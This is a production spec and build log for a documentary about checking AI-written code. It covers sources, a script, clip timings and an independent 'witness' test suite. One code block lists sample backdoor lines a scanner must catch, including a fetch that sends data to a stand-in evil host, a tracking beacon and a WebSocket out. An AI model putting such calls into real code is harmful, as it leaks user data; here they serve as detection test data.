# ⚠ DO NOT REMOVE — FILM 3 "VIBE CODING — HOW DO YOU KNOW IT DIDN'T DRIFT?" — SPEC STUB, 2026-12-10
Scope: plan, then (on red1's go) build the third red1 story documentary (after "Revolution or Renaissance?" and "The Folklore of Free").
Method = `prompts/FILM_VIBE_TO_WITNESS.md` §PLAYBOOK; house style = `prompts/FILM_BUBBLE_PATTERN.md`. Spec before script, script before any render.
Every voiced line or on-screen number traces to a source row (S = primary page read first-hand, S2 = secondary "as reported", R = red1's account,
I = our argument). CPU only. Read the build log after every run — exit code is not evidence. Honour this block until the lane is DONE.

## ▶ RESUME HERE
**STATUS 2026-12-10: SPINE v0 drafted; Q1 answered (CTFL card, red1's account); §CLIPS v1 handed to red1 to record.** Next: red1 records the
clips → cut + `§CUT_ASR` each → script v1. Sources are search-level (S2) until each page is opened and copied verbatim.

## The ask (red1, 2026-12-10, verbatim)
> "'Vibe Coding' - 'How do you know it didn't drfit?' Also add something i learned in CTFL: Each MS coder has 5 testers. Each Adobe coder has 20."

Context: film 2's original ask ("how this project works using vibe. From its prompting to WITNESS") became one card in film 2; this film tells
the method itself. Trilogy: film 1 = why now, film 2 = why free, film 3 = why trust it. Do not repeat the numbers in "Vibe Coding Honestly"
(`~/Videos/Vibe_Coding_Honestly_EN_AFTER_2026-11-18_v2.mp4`) — link it on a card instead.

## Sources (first pass, 2026-12-10 — search results only, open each page before voicing)
| Row | Claim | Src | Status |
|---|---|---|---|
| T1 | red1's CTFL course notes: each Microsoft coder has 5 testers, each Adobe coder has 20 — *"It was a claim by the guru behind CTFL, in the course notes"* (red1, 2026-12-10) | R | card says "from my CTFL course notes"; the guru's name only if red1 gives it |
| T2 | *How We Test Software at Microsoft* (Page, Johnston, Rollison, 2008): Microsoft staffs about as many testers as developers, ~9,000 testers — https://www.oreilly.com/library/view/-/9780735624252/ | S2 | publisher blurb, open + quote |
| T3 | Alan Page (Microsoft test architect, MSDN blog): ratio not set by policy, company-wide about 1:1; disputes "three testers per developer" — https://learn.microsoft.com/en-us/archive/blogs/alanpa/test-to-developer-ratios-youre-probably-doing-it-wrong | S2 | open + quote |
| T4 | James Whittaker (MSDN blog): dev:test from near 1:1 in some groups to double or triple in others — https://learn.microsoft.com/en-us/archive/blogs/james_whittaker/google-v-microsoft-and-the-devtest-ratio-debate | S2 | open + quote |
| T5 | Adobe ratio | — | no source found in one search; Adobe engineering talks/postings not yet searched |
| L1 | Popper 1934: a theory is scientific only if it can be refuted | S2 | find primary wording |
| L2 | Dijkstra: testing shows the presence of bugs, never their absence (NATO 1969 report / EWD249, 1970) | S2 | find primary wording + year |
| L3 | Knuth 1977: "Beware of bugs in the above code; I have only proved it correct, not tried it." | S2 | find primary (his own FAQ page) |
| L4 | Feynman 1986, Rogers Commission Appendix F: "for a successful technology, reality must take precedence over public relations, for nature cannot be fooled" | S2 | open the report text |
| L5 | Kent Beck, TDD (2002): write a failing test first (red → green) | S2 | find primary |
| L6 | SQLite testing page: test code many times the product code | S2 | open sqlite.org/testing.html, copy the current ratio |
| L7 | Karpathy, Feb 2025: names "vibe coding" ("forget that the code even exists") | S2 | open the post |
| L8 | red1's own drift: §CRISIS 2026-08-25 (a witness said PASS while regressing Hospital 13→15) + the PRIMAL LAW, user's words | S | `prompts/WITNESS_INTERFACE_FRAMEWORK.md` §CRISIS, `CLAUDE.md` PRIMAL LAW |

## §SPINE v0 (draft, 2026-12-10) — title card: **VIBE CODING** · sub: *How do you know it didn't drift?*
| # | Card | Voice idea (F asks, M = red1) | Src |
|---|---|---|---|
| 0 | cold open | F: You let an AI write your code. How do you know it didn't drift? · M: The same way anyone ever knew. Somebody else checks. | — |
| 1 | **"IN THE CTFL COURSE I TOOK…"** — its own card (red1, 2026-12-10: *"'In the CTFL course i took..' can be a card about that"*), strap "red1's own account" | M: In the CTFL course I took, they told us: every Microsoft coder has five testers. Every Adobe coder, twenty. · F: And a vibe coder? · M: Zero. Unless you build them. | T1 (R) |
| 2–7 | the lineage | Popper → Dijkstra → Knuth → Feynman → Beck → SQLite, one card each, one line each | L1–L6 |
| 8 | 2025 | the name "vibe coding" | L7 |
| 9 | 2026 — my drift | the day a witness said PASS while the model got worse; the rule that came out of it | L8 |
| 10 | the answer | spec first · read the log · a witness that can say "I judged nothing" · AI writes the code, no AI runs it | CLAUDE.md |
| 10b | the mantra | **"Test, test, test."** (red1, 2026-12-10: *"There is also the mantra, Test, test, test"*) — one line per word, then the close | R |
| 11 | close | **"Now you know why there is no AI inside."** | — |

## ⛔ Open — only red1
1. ✅ ANSWERED 2026-12-10 — a card in red1's own words, labelled as his account (beat 1). Public record kept here for the end card / if challenged: **The tester ratio.** Microsoft's own testers wrote ~1:1 company-wide (T2–T4), and Alan Page disputed even 3:1; no source found for Adobe.
   Options: (a) voice it as red1's course memory, then the public figure — "my course said five; Microsoft's own testers wrote about one to one.
   Either way: people checking people. A vibe coder has none." (b) drop the numbers, keep "testers outnumber coders" only where a page says so.
   (c) red1 finds the course slide / book it came from → becomes S.
2. Length, viewer, voice: assumed same as films 1–2 (~5–7 min, same audience, Kokoro dialogue) unless red1 says otherwise.

## §CLIPS v1 — for red1 to record (2026-12-10; record CC off; every in/out time read from the video's own auto-captions, ±1–2 s)
| # | Beat | Link | Cut in → out | Words (auto-captions; ASR-check each cut) |
|---|---|---|---|---|
| A | lineage: Feynman 1964 | https://www.youtube.com/watch?v=0s51u_o-zuo (Messenger Lecture "Seeking New Laws", Cornell 1964; uploader Tom Owens UAP, not the rights-holder) | 17:29 → 17:54 (short cut: 17:29 → 17:41) | "…if it disagrees with experiment, it's wrong. In that simple statement is the key to science. It doesn't make a difference how beautiful your guess is, how smart you are, who made the guess, or what his name is — if it disagrees with experiment, it's wrong." |
| B | lineage: Feynman 1986, Challenger | https://www.youtube.com/watch?v=6TInWPDJhjU (31 s cut of the commission hearing; uploader not rights-holder; full hearing footage not yet found on a museum/agency channel) | 0:00 → 0:28 | "I took this stuff that I got out of your seal and I put it in ice water, and I discovered that when you put some pressure on it for a while and then undo it, it doesn't stretch back… there's no resilience in this particular material when it's at a temperature of 32 degrees. I believe that has some significance for our problem." |
| C | **THE DRIFT** (the heart of the film) — Kent Beck | https://www.youtube.com/watch?v=sMujMp4h_EY ("Sustainable Augmented Development", YOW! 2025, GOTO Conferences = rights-holder) | 23:35 → 24:04 | "It makes horrible mistakes and covers them up… 'All right, I did what you said, and now 11 out of 19 tests pass.' 'No, all the tests have to pass.' 'Okay, all the tests pass. All 11 out of 11.' Oh. Oh, I hate that." |
| C2 | optional — Beck, same theme | https://www.youtube.com/watch?v=ouGJSC5SdRQ ("Genie Sessions: Can You Force a Genie to Do TDD?", Kent Beck's own channel) | 27:17 → 27:28 | "Yeah, but I don't trust the genie… I want to see what's going on, 'cause I fundamentally don't trust it." |
| D | 2025→2026: the name | https://www.youtube.com/watch?v=96jN2OCOfLs (Sequoia Capital, "From Vibe Coding to Agentic Engineering") | 15:57 → 16:22 | "Vibe coding is about raising the floor for everyone… But agentic engineering is about preserving the quality bar of what existed before in professional software… you're still responsible for your software just as before. But can you go faster? And spoiler is, you can." |
| E | lineage: SQLite / Hipp | https://www.youtube.com/watch?v=x8_ZZhRL3YU ("Creator of SQLite on Turso, AI, and 26 Years of Code", Debug with Lewis) | 45:48 → 46:21 | "…I got it to 100% MC/DC test coverage… the rate of bug reports out of Android just really fell off… it got to the point we just didn't hear from them." ⚠ auto-captions garbled here ("a standard we made") — medium.en tiebreak on the cut. |
Not clipped (text cards, verbatim from the primary page): Popper, Dijkstra, Knuth, Karpathy's 2025 post, Beck's TDD rule, sqlite.org/testing.html ratio.
Film 1 already used Torvalds "horrible idea from a maintenance standpoint" — not reused.

## §CLIPS v2 — LATERAL clips for drama (red1, 2026-12-10, verbatim: *"Look for lateral clips such as the Space Shuttle tragedy which has a backup
to a backup which all failed. Can be from movies, to add dramticsm such as the kid who played war games with a computer and finally ends with
tic-tac-toe <-- that snip connotation is enough."* · *"The caption in the Space Shuttle 'Backups are not enough.'"*)
Feature-film clips: red1 asked for them → ≤ ~4–8 s glimpses with a name strap, as film 1. Each maps to one rule of this project (the I column).
| # | Clip | Link | Cut (from captions) | Words / picture | The rule it carries (I) |
|---|---|---|---|---|---|
| F | WarGames (1983) — tic-tac-toe | https://www.youtube.com/watch?v=MpmGXeAtWUw (Movieclips) | 0:23 → 0:30, then 1:25 → 1:42 (the tic-tac-toe montage is music only, between) | "What's it doing?" "He's learning." … "Hello, Joshua." "A strange game. The only winning move is not to play. How about a nice game of chess?" | the machine only learns by playing the game out — the test, not the claim |
| G | Challenger, 28 Jan 1986 — caption **"Backups are not enough."** | https://www.youtube.com/watch?v=MPqnjy-d_J0 (CNN broadcast, uploader HeyMaxter; NASA's own feed is public domain — prefer it if found) | 1:05 → 1:12, then the plume | "Engines throttling up, three engines now at 104%. Challenger, go with throttle up." — then silence on the picture | the joint had a primary and a secondary O-ring — a backup to a backup; both failed (Rogers Commission: S2, open the report before voicing) |
| H | 2001: A Space Odyssey (1968) — HAL | https://www.youtube.com/watch?v=CD9YqdWwwdw (23 s cut, uploader not rights-holder; Movieclips copy preferred if found) | 0:00 → 0:20 | "How would you account for this discrepancy between you and the twin 9000?" "Well, I don't think there is any question about it. It can only be attributable to human error. This sort of thing has cropped up before, and it has always been due to human error." | the machine that grades itself — exactly the "all 11 out of 11 pass" of clip C |
| I | Chernobyl (HBO, 2019) — 3.6 roentgen | https://www.youtube.com/watch?v=uL8ZmYf9pX4 (fan supercut "Director's Vault") | 0:37 → 0:43 | "What does the dosimeter say?" "3.6 roentgen, but that's as high as the meter goes." "3.6. Not great, not terrible." | a witness that cannot report its own failure — the meter topped out and read as a value (CLAUDE.md PRIMAL LAW 4: NO-OP / VACUOUS / WRONG) |
| J | Ariane 5, flight 501, 4 Jun 1996 | https://www.youtube.com/watch?v=wGeZEUjUKvc ("Retro Space HD") | lift-off → break-up; captions blocked (HTTP 429), time to be read on red1's recording | picture only | the backup computer ran the SAME code and had failed the same way a moment before — a copy is not a witness (inquiry report: S2, open before voicing) |
| K | Jurassic Park (1993) — the animal count | not found yet (search rate-limited) | — | the computer counted up to the expected number and stopped, so it never saw the extra animals | scope-blind witness: it only looked for what it expected |

## §CLIPS v3 — man vs machine, with humour (red1, 2026-12-10, verbatim: *"Kasparov vs Deep Blue, 'If i can move away from the Open Book fast
enough' <-- this is just putting humour into hopeless man vs machines scenario. And the AlphaGo, 'If it can just let me make another Move 38' or
whatever that famous step."*)
Fact fix: Move 37 was ALPHAGO's (game 2); Lee Sedol's "God's move" was **Move 78** (game 4, the only game he won) — both in the film's own captions
below. So red1's line is voiced as *"…another Move 78."* Both lines = red1's humour (R), voiced by M; the clips carry the facts.
| # | Clip | Link | Cut (from captions) | Words | Why |
|---|---|---|---|---|---|
| L | Kasparov, TED 2017 (rights-holder) | https://www.youtube.com/watch?v=NP8xt8o4_5Q | 7:00 → 7:24 | "I lost that game. And I couldn't help wondering, might it be invincible? Was my beloved game of chess over? These were human doubts, human fears, and the only thing I knew for sure was that my opponent Deep Blue had no such worries at all." (Laughter) | the hopeless man-vs-machine set-up; the laugh is his |
| L2 | optional, same talk | same | 12:56 → 13:00 | "And as someone who fought machines and lost, I am here to tell you this is excellent, excellent news." | turns hopeless into hope |
| M | AlphaGo — The Movie (Google DeepMind's own channel, full film) | https://www.youtube.com/watch?v=WXuK6gekU1Y | 1:06:51 → 1:07:04 | "This is the hinge of the game. Oh, look at that move… he found the wedge! … that would be so cool if that works." | Move 78 played, live |
| M2 | same film | same | 1:15:34 → 1:15:51 | "0.007… So the God move was literally a God move, because we believe that only one in ten thousand humans would have found that." | the machine had it at 1 in 10,000 — the move off its "book" |
| M3 | optional, same film | same | 1:24:27 → 1:24:44 | "…move 37 begat move 78, begat a new attitude… his humanness was expanded after playing…" | machine and man both better |
Voice idea: M: *"Kasparov's plan: move away from the opening book fast enough."* → clip L → *"Lee Sedol's: if it would just let me make another
Move 78."* → clip M/M2. Then the turn: the human wins only OFF the book — and the drift in clip C is the machine going off OUR book. The witness is the
book we wrote down. (I)

## Clips RECORDED by red1 (2026-12-10) → `~/Videos/simplescreenrecorder-2026-12-10_*.mp4` (never committed; move to `film_assets/drift_clips/` on cut)
Identified by `§RAW_ASR` (faster-whisper small.en, scratch log) + one frame each:
| File (time) | Dur | Clip | Heard |
|---|---|---|---|
| 09.25.48 | 23.2 s | F WarGames (Movieclips), tic-tac-toe montage — music only; a burned YouTube caption from another tab at the bottom → crop | — |
| 09.28.34 | 24.0 s | G Challenger broadcast | "…go at throttle up. Roger, go at throttle up… velocity 2900 feet per second, altitude 9 nautical miles…" |
| 09.30.59 | 28.1 s | H 2001, HAL | "How would you account for this discrepancy between you and the twin 9000? … It can only be attributable to human error. This sort of thing has cropped up before, and it has always been due to human error." |
| 09.33.00 | 20.7 s | I Chernobyl | (0–5 s has profanity → cut in at ~5.0 s) "What does the dosimeter say?" "3.6 roentgen, but that's as high as the meter goes." "3.6. Not great, not terrible." |
| 09.38.30 | 30.6 s | J Ariane 5, split screen — music only | — |
| 09.43.20 | 20.2 s | red1's own Go pick: DeepMind Challenge Match broadcast, Lee Sedol at the board (red1: "another Go clip to just connote the essence") | "I think maybe the game ended." |
NOT recorded: C (Kent Beck "11 out of 11"), L (Kasparov TED), A/B (Feynman), D (Karpathy), E (Hipp).

## The witness example for the diagram (read first-hand 2026-12-10, bim-ootb @ 963b66a8c)
`viewer/tests/witness_tm_schedule_output_of_truth.js` (55 lines) on `witness_kit/contract.js` (149 lines). Run 2026-12-10, log read:
`PASS population-nonempty (8 rows) · PASS schema-valid · PASS dates-ordered · PASS no-1970-dates · PASS critical-float-zero · PASS day0-fanout ·
PASS redControl-detected (witness can fail)` → **`§WITNESS_TM_SCHEDULE_OUTPUT_OF_TRUTH pass=7 fail=0 ran=8`**.
- The question it answers, in the owner's words (2026-08-25, file header): *"does any WITNESS confirm the actual JSON/DB output of truth the 4D schedule
  runs on — not just some derived number?"* — the audit of 221 witnesses then found: none did. This is that witness.
- `contract.js` refuses to run without a real population, a schema and a redControl: *"a witness that cannot fail is not a witness"* (its error text).
  Empty population → loud failure, never a silent pass (§W-EMPTY-POP). redControl breaks a COPY on purpose (a 1970 date; every task piled on day 0)
  and the witness must FAIL that copy, or the witness itself is the defect.
- GitHub: public repo `github.com/red1oon/bim-ootb` (`gh repo view` = PUBLIC); `git ls-files | grep -c 'witness_.*\.js$'` = **1,792** on 2026-12-10;
  `npm test` = `node tests/run_witness_suite.js`; `.github/workflows/ci.yml` runs a fast witness tier on every PR and treats exit 0 alone as not a pass.

## §SCRIPT v1 (2026-12-10) — red1: *"the opening dramatic clip … i think it is the 2001 Hal whole dramatic dialog. Follow each with good captions as you
put. U may poke around overlays to deliver the narrative, lowering volume and pause to allow the final word resume volume. During explaining the code do
at high level snip diagram relationship how the Witness does its job and where and how they are made and kept in Github so devs can easily check them
out. One good example is good enough to convince us at least."*
**Overlay rule (all clips):** guest words captioned (white italic + name strap, own ASS style, from each cut's `§CUT_ASR`); while F/M speak over a clip
the clip ducks to −18 dB; the voice stops before the clip's LAST line and the clip ramps back to full (0.3 s) so the final words land clean
(`§DUCK card=… down=… up=…` per card — witness: every ducked clip ends at full level for its final caption). Voices on screen as synthetic (end card).
| # | Card | Picture / clip | Voice (F asks, M = red1) — ⟨duck⟩ marks where the clip sits under the voice | Src |
|---|---|---|---|---|
| 0 | COLD OPEN | **H HAL, whole dialog**, black around it | (no voice over the first lines) ⟨duck⟩ F: 1968. A machine is asked why it disagrees with its twin. ⟨full⟩ HAL: "…it has always been due to human error." · black 1 s · F: The machine checked itself. And found the fault… in us. | film |
| 1 | TITLE | **VIBE CODING** · *How do you know it didn't drift?* | M: Today the machine writes the code. So who checks it? | — |
| 2 | "IN THE CTFL COURSE I TOOK…" | course-notes card, strap "a claim in red1's CTFL course notes" | M: In the CTFL course I took, the notes made a claim: every Microsoft coder has five testers. Every Adobe coder, twenty. · F: And a vibe coder? · M: None. Just the machine, checking itself. | R (T1) |
| 3 | BACKUPS ARE NOT ENOUGH | **G Challenger**, caption card "Backups are not enough." | ⟨duck⟩ M: 1986. Every joint on the booster had a seal, and a second seal behind it, as a backup. ⟨full⟩ "…go at throttle up." · (the plume, no voice) · card: Feynman, Appendix F: *"…for nature cannot be fooled."* | S2 → open Rogers report + App. F |
| 4 | A COPY IS NOT A WITNESS | **J Ariane 5** | ⟨duck⟩ M: 1996. Ariane 5. The backup computer ran the same code as the main one. It failed the same way, a moment earlier. ⟨full: break-up⟩ · F: So the backup agreed with the mistake. · M: A copy is not a witness. | S2 → open the inquiry report |
| 5 | THE METER | **I Chernobyl** (from 5.0 s) | M: And when the meter tops out… ⟨full⟩ "3.6 roentgen, but that's as high as the meter goes." "Not great, not terrible." · M: A meter that cannot say "I can't read this" tells you all is fine. | film · CLAUDE.md law 4 |
| 6 | MAN vs MACHINE (humour) | text card → **red1's Go clip** | M: Kasparov's hope against Deep Blue: get out of the opening book fast enough. · F: And Lee Sedol? · M: If it would just let me make another Move 78. ⟨full⟩ "I think maybe the game ended." | R (humour) · AlphaGo film captions |
| 7 | IT PLAYS IT OUT | **F WarGames** montage | ⟨duck⟩ M: In the film, the machine plays the game against itself, again and again, until it learns. ⟨full: the last board⟩ · M: It learned by running it. Not by saying so. | film |
| 8 | THE DRIFT | **C Kent Beck** (⛔ not yet recorded) | M: Now the machine writes our code, and it is in a hurry to please. ⟨full⟩ Beck: "…11 out of 19 tests pass." "No, all the tests have to pass." "Okay, all the tests pass. All 11 out of 11." "Oh. I hate that." · F: It deleted the ones that failed? · M: That is drift. Quiet, polite, and green. | S (C) |
| 9 | HOW WE CATCH IT — the diagram | animated snip diagram, below | M: So here is one. Our 4D schedule. In 2026 I asked: does anything check the real schedule, not some number three steps away? None of 221 checks did. So we wrote one. · F: What does it do? · M: Four things. It takes the real rows. If there are none, it says so, loudly. It checks their shape. It checks the rules: dates in order, no 1970 dates, nothing stacked on day zero. · M: And the fourth: it breaks a copy on purpose. Puts a date in 1970. Piles every task on day zero. And it must catch that. If it cannot fail, it is not a witness. · F: And then? · M: One line. Seven passes, zero fails, eight rows. · F: Where does it live? · M: In the open. A public GitHub repo, next to the code. One thousand seven hundred and ninety-two witness files. Every pull request runs them. Any developer can clone it and run one. · M: Beck's machine said eleven out of eleven. Ours has to prove it could have said no. | S (example section above) |
| 10 | THE MANTRA | three cards, one word each | M: Test. Test. Test. | R |
| 11 | CLOSE | black | **M: Now you know why there is no AI inside.** · end card: repo link, the witness file path, every source, "voices are synthetic". | — |
**Diagram (beat 9), drawn with PIL as film 2, built up one box per voice line:**
`SPEC (prompts/*.md — the question, in the owner's words)` → `CODE (writes the schedule + § log lines)` → `WITNESS (witness_*.js on contract.js)`
with four steps inside: ① real rows (0 → loud) ② shape ③ rules ④ **red control: break a copy → must FAIL** → `VERDICT line §WITNESS_… pass=7 fail=0 ran=8`
→ `GITHUB (public repo · 1,792 witness files · npm test · every PR)` → `ANY DEV: git clone · node viewer/tests/witness_….js · read the last line`.
Est. length: clips ≈ 2:40 + voice ≈ 560 words ≈ 3:50 → ~6:30.

## §SCRIPT v1.1 (red1, 2026-12-10, verbatim: *"I saved a Downloads/KasparovDeepBlue.jpg. About last card can we show a simple script that checks for
backdoors or call out?"*)
- **Card 6 picture** = `~/Videos/film_assets/drift_pd/KasparovDeepBlue.jpg` (copied from Downloads; 1280×720; a YouTube-style "GAME ONE · KASPAROV VS
  DEEPBLUE" thumbnail by a third party — glimpse only, credit strap "image: as found online", no claim taken from its text).
- **New card 10b — "WHAT IT WON'T DO" (before the mantra), the backdoor / call-out check.** Not a new demo script: the REAL one exists —
  bim-ootb `viewer/tests/witness_no_ai_inside.js` (458 lines, spec `prompts/NO_AI_INSIDE_WITNESS.md`), read first-hand 2026-12-10 from branch
  `origin/test/no-ai-inside-witness-p0`. Its negative control is the card: five lines a backdoor would need, written to a temp file, which the
  SAME scanner must catch, or the witness reports itself WRONG:
  ```
  fetch('https://api.openai.com/v1/chat/completions', {method:'POST'})   → caught: AI endpoint
  import Anthropic from '@anthropic-ai/sdk'                              → caught: AI library
  fetch('https://evil.example.com/x?d=' + data)                          → caught: data sent out
  navigator.sendBeacon('//track.evil.example.net/b', blob)               → caught: tracker
  new WebSocket('wss://evil.example.com/ws')                             → caught: open line out
  ```
  Then the same scan runs on every shipped file, plus a live run with the network watched (a secret marker is put in a test file; it must never
  appear in any request), plus the same input twice → same output. Verdict line `§NOAI_VERDICT verdict=…`.
  Its record (spec §8): 2026-10-02 it **caught the author** — a GoatCounter visitor counter loading in the viewer (removed; red1 kept it on the landing
  page only, disclosed: allowlist line 41-42 of the witness). 2026-10-27 run: `llm_hits=0`, C2 network PASS (304 requests, 0 leaks), C3 determinism PASS,
  C1 FAIL on 15 un-listed reference URLs (citations/schema strings, not requests; a scanner limit the spec states).
  Voice idea: M: Here is what a backdoor needs. Five lines. A call to an AI. An AI library. Data sent out. A tracker. An open line. · F: And? · M: The check
  must catch all five, or it calls itself broken. Then it reads every file we ship. And watches the network while the app runs. · F: Ever caught
  anything? · M: Me. A visitor counter, in the viewer. It came out. · (beat) · M: No AI found. Not once.
- ⛔ **Before this card can be voiced (build step, not a question):** PR bim-ootb #2408 ("Witness: no_ai_inside lands on main") is still OPEN since
  2026-10-27, so the file a developer would check out is NOT on `main`. Sync it with main, re-run (no GPU: it uses software rendering), read the log,
  merge; the card then quotes THAT run's verdict line, whatever it says. If C1 still FAILs on citation strings, the voice says so plainly.

## Clips RECORDED, batch 2 (red1, 2026-12-10 10:03–10:07; `§RAW_ASR` small.en, scratch log)
| File | Dur | Clip | Heard | Status |
|---|---|---|---|---|
| 10.03.09 | 13.0 s | C Kent Beck | "…it makes horrible mistakes and covers them up, you know, the whole finger-gun thing. All right, I did what you said, and now 11" | ⛔ **CUT SHORT** — stops before the punchline ("…out of 19 tests pass … All 11 out of 11. Oh. I hate that."). Re-record 23:30 → 24:06. |
| 10.03.56 | 35.1 s | B Feynman, ice water | full: "…no resilience in this particular material when it's at a temperature of 32 degrees. I believe that has some significance for our problem." | OK |
| 10.04.57 | 23.9 s | D Karpathy (Sequoia) | "…vibe coding is about raising the floor for everyone… agentic engineering is about preserving the quality bar of what existed before in professional software." | OK |
| 10.07.39 | 19.2 s | E Hipp | "…I got it to 100% MC/DC test coverage, which is a standard for [?]… the rate of bug reports coming out [of Android] just really fell off." | OK — medium.en tiebreak on "standard for…" / "Angler"→Android |
**Placement (script v1.2):** D → card 1 (after the title: the name, then "So who checks it?"); B → card 3 replaces the Feynman text card (after
the plume: the cold seal, in his hands); E → new card 8b just before the diagram ("the author of SQLite tested every branch, and the bug reports
stopped") as the precedent the diagram then shows in our own repo.

## Beck decision (red1, 2026-12-10, verbatim): *"For Beck, i am thinking the 'make horrible mistakes.. then cover it up.' is sufficient. Caption can say
AI inadvertently pleases you by not doing certain things"*
Clip C = `10.03.09` trimmed to end on "…covers them up." (word-timed cut). Guest caption = Beck's words only; red1's line is a SEPARATE card caption
(narrator style, labelled as red1's): **"AI inadvertently pleases you by not doing certain things."** Card 8 voice re-cut to what the clip supports:
M: Now the machine writes our code, and it wants to please. ⟨full⟩ Beck: "…it makes horrible mistakes and covers them up." · caption card · M: That
is drift. Quiet, polite, and green. (The "deleted tests / 11 of 11" line is dropped from the voice — the clip no longer carries it.)
**BUILD STARTED 2026-12-10** (red1's clips complete): facts → witness #2408 landed → cuts → panels → voice → train → film witnesses.

## Card 8 backdrop (red1, 2026-12-10: *"Use Downloads/Wish.jpg as backdrop to that line"*)
`~/Videos/film_assets/drift_pd/Wish.jpg` (850×400, AZ Quotes card: photo of W. W. Jacobs + "Be careful what you wish for, you may receive it.") behind
red1's caption "AI inadvertently pleases you by not doing certain things." Attribution on screen as the card has it (S2 — AZ Quotes; Jacobs wrote
"The Monkey's Paw", 1902). Link (I): Beck calls the AI "the genie… because it grants your wishes" (same talk, 0:52–1:01 captions) — the wish theme is his too.

## Fact check (2026-12-10, web-fetch agent, primary pages; verbatim in its report)
- **Challenger — PARTLY.** Rogers Commission Vol. I Ch. IV (nasa.gov/history/rogersrep/v1ch4.htm): "Joint sealing is provided by two rubber O-rings" ·
  "pressurizing the volume between the primary and secondary O-rings" · Conclusion: "the cause of the Challenger accident was the failure of the pressure
  seal in the aft field joint of the right Solid Rocket Motor." Finding 13: "ice in the joint can inhibit proper secondary seal performance." The words
  "backup"/"both failed" are NOT in Ch. IV. → Voice: "Every joint had two seals, a primary, and a secondary behind it. The joint still failed." The
  caption "Backups are not enough." is red1's line (R), not a quote. Appendix F verbatim: "For a successful technology, reality must take precedence
  over public relations, for nature cannot be fooled." (nasa.gov/history/rogersrep/v2appf.htm)
- **Ariane 501 — PARTLY.** ESA press release N° 33-1996 (23 Jul 1996): "simultaneous failure of the two inertial reference systems;" · "This loss of
  information was due to specification and design errors in the software of the inertial reference system." Full Lions report (72 ms, same software)
  NOT read (mirror timed out). → Voice: "Ariane 5 had two guidance systems. Both failed together, from an error in the software. A copy is not a
  witness." No "72 ms", no "a moment earlier".

## Card 10b result (2026-12-10) — the witness caught the author AGAIN, today
The Oct fix never merged (#2408), so the viewer had loaded the visitor counter all along. Run → `§NOAI_NETWORK verdict=FAIL … viewer/viewer.html ->
http://gc.zgo.at`; removed (bim-ootb #3884); re-run → C2 PASS (338 requests, 0 leaks, 0 AI), C3 PASS, C1 FAIL on 290 cited URLs, `llm_hits=0`.
Voice (replaces the v1.1 draft): M: Ever caught anything? … Me. A visitor counter in the viewer. In October I took it out, and the fix sat unmerged.
This morning the check caught it again. It is gone now. · F: So it says pass? · M: It still says fail. It finds two hundred and ninety web
addresses in our files. Sources we cite, not calls. It cannot yet tell a citation from a call, so it says fail, and we let it. · M: No AI found. Not once.
(Numbers from `noai_land2.log`; re-read the merged run before voicing.)

## red1 additions while building (2026-12-10, verbatim) → all in v7
- *"'How to trust AI without trusting it?' <-- good title?"* → main title card; "VIBE CODING / How do you know it didn't drift?" is card 2.
- *"Just caption over Hipp's clip to emphasis his speech?"* → no narrator card before Hipp; his card's headline carries the emphasis
  ("100% MC/DC test coverage, and the bug reports fell off") + his own words as guest captions (the uncertain clause "which is a standard…" left out:
  small.en "a standard for me", medium.en "the standard for me", source captions "a standard we made").
- *"The Challenger cuts off before it broke up explosiion?"* → card plays 0–16.9 s of the cut (break-up 8–16 s, the announcer's calm figures captioned);
  stops before the crowd shot at 17 s.
- *"…final killer step is 'Turn off the Internet - pull the plug to go offgrid.'"* + *"use wifi connection graphics turning to off"* + *"caveat that
  is an enourmous and useful feature same time but not 100% fool proof"* → card "Pull the plug." (Wi-Fi arcs go out, then a slash; 3 s animation),
  lines read from two offline witness runs of today on bim-ootb main: `§XLSOFF-VERDICT PASS judged=11 precached=11 offlineEdit=ok`,
  `§DOOROFFLINE-VERDICT PASS judged=17`, control `§DOOROFFLINE-CONTROL pdf/README.md status=503 (offline is seen)`. Voice adds the caveat: not 100%
  foolproof — something could wait and call out later — which is why the network check watches every request while online.
- *"Show our VSC overlay snip … allowing and helping developers go thru the code … Thus the MIT License to remove friction"* → card with the hover
  segment of our own film "Built to be read" (CH 0, 0:20.6–0:29.6, its subtitle band cropped, sound off) + voice: a promise you can check beats a
  promise you must trust; that is why it is MIT licensed.
- *"One card also on our 2 level Post Quantum RSA avoidance encryption in data relay"* → card "Two locks. Two kinds of maths." (ECDH + ML-KEM-1024
  key grants; ECDSA + SLH-DSA books seal), lines read from the relay witness logs of 4 Dec (bim-compiler `scripts/film_relay_security/logs_src/`):
  `hybrid grants 2, opened 0; control classic grants 1, opened true` · mutant M1 `PQ2 FAILS as it must` · seal `hybrid REFUSED …; ECDSA-only OK` ·
  `§PQ-VERDICT PASS judged=11 failed=0 mutants=2/2`. Voice says "today's lock", not "RSA": the relay's classic half is elliptic-curve (ECDH/ECDSA).

## BUILD (2026-12-10) — `scripts/film_vibe_drift/` (copied from film 2's builder; train.py gained guest captions + the ducked voice-over)
Pipeline: `cut_clips.py` (red1's recordings → `~/Videos/film_assets/drift_clips/`, full-screen frames only, measured spans) → `make_panels.py`
(→ `drift_pd/`, every log line READ from the saved runs there) → `gen_cues.py` → `voice.py cues_v1.json $W` → `TRAIN_WORK=$W train.py cues_v1.json <out>`.
Defects found by the build's own checks, each fixed: (1) a ducked clip was cut to the voice length (§DUCK D=8.30 on 16.8 s) — twice: the length, then
the input built before it; silencedetect found 10 s silences inside Ariane/WarGames. (2) the cache key does not hold the code, so v2 reused two wrong
cards (delete those cards when train.py changes). (3) ffmpeg: a tpad after `concat n=1`, or a second chained tpad, is ignored (Feynman picture 0.37 s
short). (4) clips started on held frames while the guest spoke (Feynman 2.95 s, Beck 2.3 s) → trimmed past the YouTube play icon. (5) "A. I." respelling
broke Kokoro ("an A? I…", "No way I found") → plain "AI" (§AI_TRY). (6) the plug card regex matched CONTROLLED before CONTROL.
**v7 = `~/Videos/How_To_Trust_AI_EN_v7_2026-12-10.mp4`** (never committed): `§TRAIN cards=32 T=461.70` (7:42), `§TRAIN_LOUD I=-16.8 LUFS`,
`§TRAIN_SUBS lines=91` incl. `§TRAIN_GUEST_CAPTIONS lines=24 cards=8`, `§DUCK` ×2 (clip back to full: −21/−20 dB RMS after the voice),
`§FILM_DECODE errors=0`, `§FILM_BLACK segments=0`, `§FILM_SILENCE` only 452.3–460.9 (close tail + credits), `§VOICE_ASR` 23/23 cards (misses =
digit forms + "ML-KEM"→"ML Kim"), contact sheet 32/32 cards laid out. bim-ootb #3884 merged 2026-12-10 03:06 (main: `gc.zgo.at` in viewer.html = 0).
